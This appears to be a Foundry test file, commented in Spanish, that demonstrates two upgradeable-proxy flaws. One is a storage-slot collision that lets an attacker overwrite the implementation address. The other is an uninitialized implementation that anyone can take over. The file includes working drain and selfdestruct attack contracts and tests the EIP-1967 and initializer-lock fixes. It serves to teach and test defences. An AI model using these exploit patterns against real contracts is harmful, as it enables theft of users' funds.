// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {LogicV1} from "../src/E2_Logic.sol";
import {ProxyVulnerable} from "../src/E2_ProxyVulnerable.sol";
import {ProxyFixed} from "../src/E2_ProxyFixed.sol";
import {WalletLogic, WalletLogicFixed} from "../src/E2b_Initializer.sol";

// Código del atacante: no tiene variables de estado y solo tiene sentido ejecutado por delegatecall.
contract Evil {
    // chau tus ETH
    function drain() external {
        // En el contexto del proxy address(this) = proxy, msg.sender = atacante.
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "drain failed");
    }
}

// Implementación vacía para medir el overhead del proxy sin que la colisión altere la medición.
// No toca storage, así que sirve para medir únicamente el costo del proxy en E2GasTes
contract Noop {
    function ping() external pure returns (uint256) {
        return 1;
    }
}

// Se usa en la variante B para mostrar que el atacante ejecuta código arbitrario por delegatecall
// y vacía el ETH de WalletLogic
contract Killer {
    function kill(address payable to) external {
        selfdestruct(to);
    }
}

contract E2Test is Test {
    address attacker = makeAddr("attacker");
    address deployer = makeAddr("deployer");

    // ---------------------------------------------------------------------
    // A. Colisión de storage: el exploit
    // ---------------------------------------------------------------------
    function test_E2_colision_de_storage_secuestra_el_proxy() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyVulnerable proxy = new ProxyVulnerable(address(logic));
        vm.deal(address(proxy), 10 ether); // el proxy guarda los fondos
        Evil evil = new Evil();

        // El legal para cambiar la implementación está protegido
        vm.prank(attacker);
        vm.expectRevert("only owner");
        proxy.upgradeTo(address(evil));

        // usamos setValue para saltearnos el control de acceso
        // setValue escribe value en el slot 0, que en el proxy es su implementation.
        vm.prank(attacker);
        LogicV1(address(proxy)).setValue(uint256(uint160(address(evil))));
        assertEq(proxy.implementation(), address(evil), "la implementacion fue pisada");

        // Desde ahora el proxy ejecuta el codigo del atacante con el balance del proxy.
        vm.prank(attacker);
        Evil(address(proxy)).drain();
        assertEq(address(proxy).balance, 0);
        assertEq(attacker.balance, 10 ether);
    }

    // ---------------------------------------------------------------------
    // A. El mismo ataque contra el fix, tendria que mantener los ETH
    // ---------------------------------------------------------------------
    function test_E2_fix_eip1967_el_mismo_ataque_no_funciona() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        vm.deal(address(proxy), 10 ether);
        Evil evil = new Evil();

        vm.prank(attacker);
        LogicV1(address(proxy)).setValue(uint256(uint160(address(evil))));
        // setValue escribió el slot 0 del proxy pero ahora ahi no se encuentra la implementacion ni admin
        assertEq(LogicV1(address(proxy)).value(), uint256(uint160(address(evil))));
        // la implementacion sigue en el Slot que le asignamos
        assertEq(proxy.implementation(), address(logic));

        // cuando atacante haga drain() el proxy revierte porque no tiene la logica
        vm.prank(attacker);
        vm.expectRevert();
        Evil(address(proxy)).drain();
        assertEq(address(proxy).balance, 10 ether);
        assertEq(attacker.balance, 0);
    }

    // El fix no nos cambia nada de el uso legitimo
    function test_E2_fix_el_uso_legitimo_y_el_upgrade_del_admin_siguen_andando() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        LogicV1(address(proxy)).setValue(42);
        assertEq(LogicV1(address(proxy)).value(), 42);

        LogicV1 logic2 = new LogicV1();
        vm.prank(attacker);
        vm.expectRevert("only admin");
        proxy.upgradeTo(address(logic2));
        vm.prank(deployer);
        proxy.upgradeTo(address(logic2));
        assertEq(proxy.implementation(), address(logic2));
        assertEq(LogicV1(address(proxy)).value(), 42, "el estado sobrevive al upgrade");
    }

    // Los slots calculados coinciden con los del estandar EIP-1967.
    function test_E2_fix_los_slots_son_los_de_eip1967() public {
        LogicV1 logic = new LogicV1();
        vm.prank(deployer);
        ProxyFixed proxy = new ProxyFixed(address(logic));
        bytes32 implSlot = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
        bytes32 adminSlot = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;
        assertEq(address(uint160(uint256(vm.load(address(proxy), implSlot)))), address(logic));
        assertEq(address(uint160(uint256(vm.load(address(proxy), adminSlot)))), deployer);
        // y el slot 0 del proxy queda libre para la lógica
        assertEq(vm.load(address(proxy), bytes32(0)), bytes32(0));
    }

    // ---------------------------------------------------------------------
    // B. Implementacion sin inicializar
    // ---------------------------------------------------------------------
    function test_E2b_implementacion_sin_inicializar_la_toma_cualquiera() public {
        WalletLogic logic = new WalletLogic();
        ProxyFixed proxy = new ProxyFixed(address(logic));
        address alice = makeAddr("alice");
        WalletLogic(address(proxy)).init(alice); // el proxy sí se inicializa
        assertEq(WalletLogic(address(proxy)).owner(), alice);
        assertEq(logic.owner(), address(0), "la implementacion quedo sin inicializar");

        vm.prank(attacker);
        logic.init(attacker);               // cualquiera puede inicializarlo
        assertEq(logic.owner(), attacker);

        // y como owner ejecuta codigo arbitrario por delegatecall en el contexto de la implementacion:
        // con este Killer se lleva el ETH.
        vm.deal(address(logic), 1 ether);
        Killer k = new Killer();
        vm.prank(attacker);
        logic.execute(address(k), abi.encodeCall(Killer.kill, (payable(attacker))));
        assertEq(attacker.balance, 1 ether);
        assertEq(address(logic).balance, 0);
    }

    function test_E2b_fix_la_implementacion_queda_bloqueada_y_el_proxy_se_inicializa_una_vez() public {
        WalletLogicFixed logic = new WalletLogicFixed();
        ProxyFixed proxy = new ProxyFixed(address(logic));
        address alice = makeAddr("alice");
        WalletLogicFixed(address(proxy)).init(alice);   // proxy se inicializa bien
        assertEq(WalletLogicFixed(address(proxy)).owner(), alice);

        vm.prank(attacker);
        vm.expectRevert("already initialized");
        logic.init(attacker); // intenta inicializar el atacante la implementacion
        vm.prank(attacker);
        vm.expectRevert("delegatecall failed"); // el proxy ya tiene el flag de inicializacion prendido por lo que revierte
        WalletLogicFixed(address(proxy)).init(attacker); // re-init del proxy: bloqueado
        assertEq(logic.owner(), address(0));
    }
}

// Costo del fix, proxies desplegados en setUp (el test arranca "en frío") y una implementación 
// que no toca storage.
contract E2GasTest is Test {
    ProxyVulnerable pv;
    ProxyFixed pf;

    function setUp() public {
        Noop n = new Noop();
        pv = new ProxyVulnerable(address(n));
        pf = new ProxyFixed(address(n));
    }

    function test_gas_ping_por_ProxyVulnerable() public {
        uint256 g = gasleft();
        (bool ok,) = address(pv).call(abi.encodeCall(Noop.ping, ()));
        emit log_named_uint("gas ping() por ProxyVulnerable", g - gasleft());
        assertTrue(ok);
    }

    function test_gas_ping_por_ProxyFixed() public {
        uint256 g = gasleft();
        (bool ok,) = address(pf).call(abi.encodeCall(Noop.ping, ()));
        emit log_named_uint("gas ping() por ProxyFixed     ", g - gasleft());
        assertTrue(ok);
    }
}
